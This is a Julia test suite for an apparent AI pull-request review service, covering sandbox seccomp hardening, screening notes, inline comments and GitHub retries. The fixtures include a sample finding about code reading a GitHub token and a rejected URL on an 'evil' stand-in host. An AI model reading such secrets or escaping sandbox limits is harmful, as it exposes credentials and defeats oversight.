    @test AIReview.screen_model(cfg, mkjob2("CONTRIBUTOR")) == cfg["models"]["default"]

    note = AIReview.screen_note((; safe=false, verdict="suspicious", summary="Reads a token.",
                                 concerns=[Dict("file" => "src/a.jl", "line" => 13, "reason" => "reads GITHUB_TOKEN")], model="opus"))
    @test occursin("judged it **suspicious**", note) && occursin("`src/a.jl:13`: reads GITHUB_TOKEN", note)
    @test JSON.parse(read(joinpath(AIReview.PROMPTS, "screen-schema.json"), String))["required"] == ["verdict", "summary", "concerns"]
end

@testset "sandbox hardening" begin
    default = JSON.parse("""{"defaultAction": "SCMP_ACT_ERRNO", "syscalls": [
        {"names": ["read", "clone", "clone3", "unshare", "mount"], "action": "SCMP_ACT_ALLOW"},
        {"names": ["setns"], "action": "SCMP_ACT_ERRNO", "errnoRet": 1}]}""")
    rules = AIReview.tightened_seccomp(default)["syscalls"]
    @test rules[1]["names"] == ["read"]
    @test !any(r -> r["names"] == ["setns"], rules)
    clone = only(filter(r -> r["names"] == ["clone"], rules))
    @test clone["action"] == "SCMP_ACT_ALLOW" && only(clone["args"])["value"] == 0x7E020000
    @test only(filter(r -> r["names"] == ["clone3"], rules))["errnoRet"] == 38
    @test "unshare" in rules[end]["names"] && "setns" in rules[end]["names"] && rules[end]["action"] == "SCMP_ACT_ERRNO"
    @test default["syscalls"][1]["names"] == ["read", "clone", "clone3", "unshare", "mount"]

    d = mktempdir(); write(joinpath(d, "x"), "y"^5000)
    disk(free, job) = AIReview.merge_defaults(cfg, Dict{String,Any}("runner" => Dict{String,Any}("min_free_gb" => free, "max_job_gb" => job)))
    @test occursin("free disk space", AIReview.disk_problem(disk(10^9, 50), d))
    @test occursin("passed 0 GB", AIReview.disk_problem(disk(0, 0), d))
    @test AIReview.disk_problem(disk(0, 50), d) === nothing
    text, code, _, why = AIReview.guarded_capture(disk(10^9, 50), `sleep 1`, "air-none", d; every=0.2)
    @test code == 0 && occursin("free disk space", why)
end

@testset "CI without check runs" begin
    server = HTTP.serve!("127.0.0.1", 0) do req
        path = first(split(req.target, '?'))
        endswith(path, "/check-runs") && return HTTP.Response(403, "Resource not accessible by personal access token")
        body = endswith(path, "/actions/runs") ?
            Dict("workflow_runs" => [Dict("name" => "CI", "status" => "completed", "conclusion" => "failure")]) :
            Dict("statuses" => [Dict("context" => "buildkite/flux", "state" => "success", "description" => "Passed")])
        HTTP.Response(200, ["Content-Type" => "application/json"], JSON.json(body))
    end
    try
        gh = AIReview.GitHub("http://127.0.0.1:$(HTTP.port(server))", "FluxML", 0, 0, "", "t", typemax(DateTime))
        @test AIReview.ci_summary(gh, "FluxML/Flux.jl", "s1") ==
              "- workflow `CI`: completed, failure\n- status `buildkite/flux`: success — Passed"
    finally
        close(server)
    end
end

@testset "GPU environment" begin
    w = mktempdir()
    head = mkpath(joinpath(w, "head")); base = mkpath(joinpath(w, "base"))
    write(joinpath(head, "Project.toml"), "name = \"Foo\"\nuuid = \"7a1f5c3e-0b2d-4c6e-9f81-2d3c4b5a6e70\"\n")
    write(joinpath(base, "Project.toml"), "[deps]\nCUDA = \"052768ef-5323-5732-b1bb-66c8b64840ba\"\n")
    @test AIReview.is_package(head) && !AIReview.is_package(base) && !AIReview.is_package(joinpath(w, "none"))
    mkpath(AIReview.gpu_env(w, "head"))
    @test AIReview.run_project(w, "head", true) == "/depot/review/environments/gpu-head"
    @test AIReview.run_project(w, "head", false) == "/work/head"
    @test AIReview.run_project(w, "base", true) == "/work/base"
    for g in (String[], ["head", "base"])
        ex = Meta.parseall(AIReview.install_script(g))
        @test !any(e -> e isa Expr && e.head in (:error, :incomplete), ex.args)
    end
    @test occursin("for d in [\"head\"]", AIReview.install_script(["head"]))
end

@testset "upkeep schedule" begin
    d = mktempdir()
    foreach(n -> touch(joinpath(d, n)), ("images-built", "depot-refreshed", "registry-updated"))
    due(h; hour_now=10, c=cfg) = AIReview.upkeep_due(c, d; t=time() + 3600h, hour_now)
    @test due(0.5) == []
    @test due(1.5) == [:registry]
    @test due(13; hour_now=4) == [:refresh]
    @test due(13; hour_now=10) == [:registry]
    @test due(49) == [:refresh]
    @test due(24 * 7 + 1) == [:images, :refresh]
    @test due(24 * 7 + 1; c=AIReview.merge_defaults(cfg, Dict{String,Any}("runner" => Dict{String,Any}("rebuild_days" => 0)))) == [:refresh]
    rm(joinpath(d, "depot-refreshed"))
    @test due(0.1) == [:refresh]
end

@testset "comments on specific lines" begin
    diff = """
    diff --git a/src/a.jl b/src/a.jl
    --- a/src/a.jl
    +++ b/src/a.jl
    @@ -10,4 +10,5 @@ module A
     f(x) = x
    -g(x) = 1
    +g(x) = 2
    +h(x) = 3
     end
    \\ No newline at end of file
    diff --git a/src/new.jl b/src/new.jl
    --- /dev/null
    +++ b/src/new.jl
    @@ -0,0 +1,2 @@
    +k() = 1
    ++++ b/odd
    diff --git a/src/gone.jl b/src/gone.jl
    --- a/src/gone.jl
    +++ /dev/null
    @@ -1 +0,0 @@
    -x = 1
    """
    dl = AIReview.diff_lines(diff)
    @test dl == Dict("src/a.jl" => Set(10:13), "src/new.jl" => Set(1:2))
    f(sev, file, line; title="t") = Dict{String,Any}("severity" => sev, "file" => file, "line" => line, "title" => title, "explanation" => "e @someone")
    out = Dict{String,Any}("findings" => Any[f("major", "/work/repo/src/a.jl", 11), f("blocker", "src/a.jl", 30), f("minor", "src/a.jl", 12),
                                             f("blocker", "src/new.jl", 2), f("major", "src/gone.jl", 1)])
    inl = AIReview.inline_findings(out, dl)
    @test [(x["file"], x["line"]) for x in inl] == [("src/a.jl", 11), ("src/new.jl", 2)]
    body = AIReview.render_inline(inl[1])
    @test occursin("<!-- ai-review inline key=$(AIReview.inline_key(inl[1])) -->", body) && occursin("🤖 **🟠 Major: t**", body)
    @test occursin("@\u200bsomeone", body)
    summary = render_review(out, fakectx(mkjob()); model_name="M", inline=inl)
    @test occursin("(see the comment on that line)", summary) && count("e @\u200bsomeone", summary) == 3
    @test occursin("<details><summary>Checks and limitations</summary>", render_review(Dict{String,Any}("checks_run" => ["a"]), fakectx(mkjob()); model_name="M"))

    posted = Ref{Any}(nothing)
    existing = Ref(Any[])
    fail = Ref(false)
    server = HTTP.serve!("127.0.0.1", 0) do req
        path = first(split(req.target, '?'))
        path == "/user" && return HTTP.Response(200, ["Content-Type" => "application/json"], JSON.json(Dict("login" => "me")))
        if endswith(path, "/reviews")
            fail[] && return HTTP.Response(422, "Line could not be resolved")
            posted[] = JSON.parse(String(req.body))
            return HTTP.Response(200, ["Content-Type" => "application/json"], "{}")
        end
        HTTP.Response(200, ["Content-Type" => "application/json"], JSON.json(existing[]))
    end
    try
        gh = AIReview.GitHub("http://127.0.0.1:$(HTTP.port(server))", "FluxML", 0, 0, "", "t", typemax(DateTime))
        ctx = fakectx(mkjob())
        @test AIReview.post_inline!(gh, ctx, inl, "M"; log=_ -> nothing) == inl
        @test posted[]["event"] == "COMMENT" && posted[]["commit_id"] == ctx.job.sha
        @test [(c["path"], c["line"], c["side"]) for c in posted[]["comments"]] == [("src/a.jl", 11, "RIGHT"), ("src/new.jl", 2, "RIGHT")]
        mine(x; login="me", line=x["line"]) = Dict("user" => Dict("login" => login), "path" => x["file"], "line" => line, "body" => AIReview.render_inline(x))
        existing[] = [mine(inl[1]), mine(inl[2]; login="mallory")]
        posted[] = nothing
        AIReview.post_inline!(gh, ctx, inl, "M"; log=_ -> nothing)
        @test [c["path"] for c in posted[]["comments"]] == ["src/new.jl"]
        existing[] = [mine(inl[1]), mine(inl[2])]
        posted[] = nothing
        @test AIReview.post_inline!(gh, ctx, inl, "M"; log=_ -> nothing) == inl && posted[] === nothing
        existing[] = [mine(inl[1]; line=nothing)]
        fail[] = true
        @test AIReview.post_inline!(gh, ctx, inl, "M"; log=_ -> nothing) == Any[]
    finally
        close(server)
    end
end

@testset "requested reviews" begin
    @test AIReview.parse_ref("FluxML/Flux.jl#2887") == "FluxML/Flux.jl#2887"
    @test AIReview.parse_ref(" https://github.com/FluxML/Flux.jl/pull/2887/files ") == "FluxML/Flux.jl#2887"
    @test AIReview.parse_ref("https://github.com/JuliaML/MLUtils.jl/issues/12#issuecomment-1") == "JuliaML/MLUtils.jl#12"
    @test_throws ErrorException AIReview.parse_ref("Flux.jl#1")
    @test_throws ErrorException AIReview.parse_ref("https://evil.example/FluxML/Flux.jl/pull/1")
    @test AIReview.command_text(AIReview.REVIEW_COMMAND, "/ai-review review please") == "please"
    @test AIReview.command_text(AIReview.REVIEW_COMMAND, "/ai-review reviewer") === nothing

    cfg = AIReview.load_config(Dict{String,Any}("github" => Dict{String,Any}("repos" => ["Flux.jl"]),
                                                "mode" => Dict{String,Any}("state_dir" => mktempdir())))
    @test !AIReview.service_running(cfg)
    write(AIReview.pid_path(cfg), string(getpid()))
    @test AIReview.service_running(cfg)
    p = run(`true`; wait=false)
    pid = getpid(p)
    wait(p)
    write(AIReview.pid_path(cfg), string(pid))
    @test !AIReview.service_running(cfg)

    item(n; state="open", pr=true) = Dict("number" => n, "state" => state, "title" => "t", "labels" => [],
                                          "user" => Dict("login" => "someone"), "author_association" => "NONE",
                                          "head" => Dict("sha" => "abc$n"), (pr ? ["pull_request" => Dict()] : [])...)
    reacted = Any[]
    server = HTTP.serve!("127.0.0.1", 0) do req
        path = first(split(req.target, '?'))
        json(x, s=200) = HTTP.Response(s, ["Content-Type" => "application/json"], JSON.json(x))
        req.method == "POST" && endswith(path, "/reactions") && (push!(reacted, (path, JSON.parse(String(req.body))["content"])); return json(Dict(), 201))
        path in ("/repos/FluxML/Flux.jl/issues/1", "/repos/FluxML/Flux.jl/pulls/1") && return json(item(1))
        path == "/repos/FluxML/Flux.jl/issues/2" && return json(item(2; state="closed", pr=false))
        path == "/repos/FluxML/NNlib.jl/issues/3" && return json(item(3; pr=false))
        json(Dict("message" => "Not Found"), 404)
    end
    try
        gh = AIReview.GitHub("http://127.0.0.1:$(HTTP.port(server))", "FluxML", 0, 0, "", "t", typemax(DateTime))
        st = State(tempname(), empty_state())
        reg = AIReview.Registry("me", AIReview.Instance[])
        for (ref, comment) in [("FluxML/Flux.jl#1", nothing), ("https://github.com/FluxML/Flux.jl/issues/2", nothing),
                               ("FluxML/NNlib.jl#3", nothing), ("FluxML/Flux.jl#1", Dict("repo" => "FluxML/Flux.jl", "id" => 7))]
            AIReview.request!(cfg, ref; comment)
            sleep(0.01)
        end
        @test length(AIReview.pending_requests(cfg)) == 4
        logs = String[]
        @test AIReview.process_requests!(cfg, gh, st, reg; log=l -> push!(logs, l), gate=_ -> (ok=false, reason="busy"),
                                         review=_ -> error("ran")) == (ran=0, paused=true)
        @test length(AIReview.pending_requests(cfg)) == 4
        ran = Int[]
        review(job) = (push!(ran, job.number);
                       push!(st.data["prs"]["$(job.repo)#$(job.number)"]["reviews"], Dict{String,Any}("sha" => job.sha, "at" => isotime(), "model" => "m")); Dict())
        @test AIReview.process_requests!(cfg, gh, st, reg; log=l -> push!(logs, l), gate=_ -> (ok=true, reason=""), review) ==
              (ran=1, paused=false)
        @test ran == [1] && isempty(AIReview.pending_requests(cfg))
        @test any(contains("FluxML/Flux.jl#2: closed"), logs) && any(contains("NNlib.jl#3: not a watched repository"), logs)
        @test any(contains("FluxML/Flux.jl#1: already reviewed since the request"), logs)
        @test reacted == [("/repos/FluxML/Flux.jl/issues/comments/7/reactions", "confused")]
    finally
        close(server)
    end
end

@testset "GitHub failures" begin
    @test AIReview.transient(AIReview.GitHubError(503, "GET", "u", "")) && AIReview.transient(AIReview.GitHubError(429, "GET", "u", ""))
    @test AIReview.transient(AIReview.GitHubError(403, "GET", "u", "You have exceeded a secondary rate limit"))
    @test !AIReview.transient(AIReview.GitHubError(403, "GET", "u", "Resource not accessible")) && !AIReview.transient(AIReview.GitHubError(404, "GET", "u", ""))
    @test AIReview.transient(EOFError()) && !AIReview.transient(ErrorException("x")) && !AIReview.transient(SystemError("open", 2))

    hits = Dict{String,Int}()
    server = HTTP.serve!("127.0.0.1", 0) do req
        path = first(split(req.target, '?'))
        n = hits[path] = get(hits, path, 0) + 1
        json(x, s=200) = HTTP.Response(s, ["Content-Type" => "application/json"], JSON.json(x))
        path == "/flaky" && return n <= 2 ? HTTP.Response(503, "busy") : json(Dict("ok" => true))
        path == "/post502" && return HTTP.Response(502, "bad gateway")
        path == "/post503" && return HTTP.Response(503, "busy")
        path == "/repos/FluxML/Zygote.jl/pulls/1" && return HTTP.Response(503, "busy")
        req.method == "POST" && endswith(path, "/reactions") && return json(Dict(), 201)
        path in ("/repos/FluxML/Flux.jl/issues/1", "/repos/FluxML/Flux.jl/pulls/1") &&
            return json(Dict("number" => 1, "state" => "open", "title" => "t", "labels" => [], "pull_request" => Dict(),
                             "user" => Dict("login" => "someone"), "author_association" => "NONE", "head" => Dict("sha" => "abc")))
        json(Dict("message" => "Not Found"), 404)
    end
    waits = AIReview.GITHUB_RETRY_WAITS[]
    AIReview.GITHUB_RETRY_WAITS[] = [0.01, 0.01, 0.01]
    try
        gh = AIReview.GitHub("http://127.0.0.1:$(HTTP.port(server))", "FluxML", 0, 0, "", "t", typemax(DateTime))
        @test AIReview.ghget(gh, "/flaky")["ok"] && hits["/flaky"] == 3
        @test_throws AIReview.GitHubError AIReview.ghpost(gh, "/post502", Dict())
        @test hits["/post502"] == 1                                   # may have gone through: not repeated
        @test_throws AIReview.GitHubError AIReview.ghpost(gh, "/post503", Dict())
        @test hits["/post503"] == 4

        calls = Ref(0)
        @test AIReview.with_retries(() -> (calls[] += 1) < 3 ? throw(AIReview.GitHubError(503, "POST", "u", "")) : :posted;
                                    log=identity, waits=[0.0, 0.0, 0.0]) == :posted
        @test_throws ErrorException AIReview.with_retries(() -> error("bug"); log=identity, waits=[0.0])
        logs = String[]
        @test AIReview.stale_after_review(Dict{String,Any}(), gh, nothing, mkjob(); log=l -> push!(logs, l)) === nothing
        @test occursin("posting anyway", only(logs))

        cfg = AIReview.load_config(Dict{String,Any}("github" => Dict{String,Any}("repos" => ["Flux.jl"]),
                                                    "mode" => Dict{String,Any}("state_dir" => mktempdir())))
        st = State(tempname(), empty_state())
        st.data["prs"]["FluxML/Flux.jl#1"] = Dict{String,Any}("seen" => Dict{String,Any}(), "baseline" => "",
            "reviews" => Any[Dict{String,Any}("sha" => "abc", "at" => isotime(now(UTC) + Minute(1)), "failed" => "x")])
        reg = AIReview.Registry("me", AIReview.Instance[])
        AIReview.request!(cfg, "FluxML/Flux.jl#1"; comment=Dict("repo" => "FluxML/Flux.jl", "id" => 9))
        down(job) = throw(AIReview.GitHubError(503, "GET", "u", "busy"))
        open_gate = _ -> (ok=true, reason="")
        for k in 1:AIReview.REQUEST_MAX_ATTEMPTS-1
            @test AIReview.process_requests!(cfg, gh, st, reg; log=identity, gate=open_gate, review=down) == (ran=0, paused=true)
            @test JSON.parsefile(only(AIReview.pending_requests(cfg)))["attempts"] == k
        end
        @test AIReview.process_requests!(cfg, gh, st, reg; log=identity, gate=open_gate, review=down) == (ran=0, paused=false)
        @test isempty(AIReview.pending_requests(cfg)) && get(hits, "/repos/FluxML/Flux.jl/issues/comments/9/reactions", 0) == 1
        AIReview.request!(cfg, "FluxML/Flux.jl#1")                   # a failed attempt is not a review
        @test AIReview.process_requests!(cfg, gh, st, reg; log=identity, gate=open_gate, review=_ -> Dict()) == (ran=1, paused=false)
    finally
        AIReview.GITHUB_RETRY_WAITS[] = waits
        close(server)
    end
end
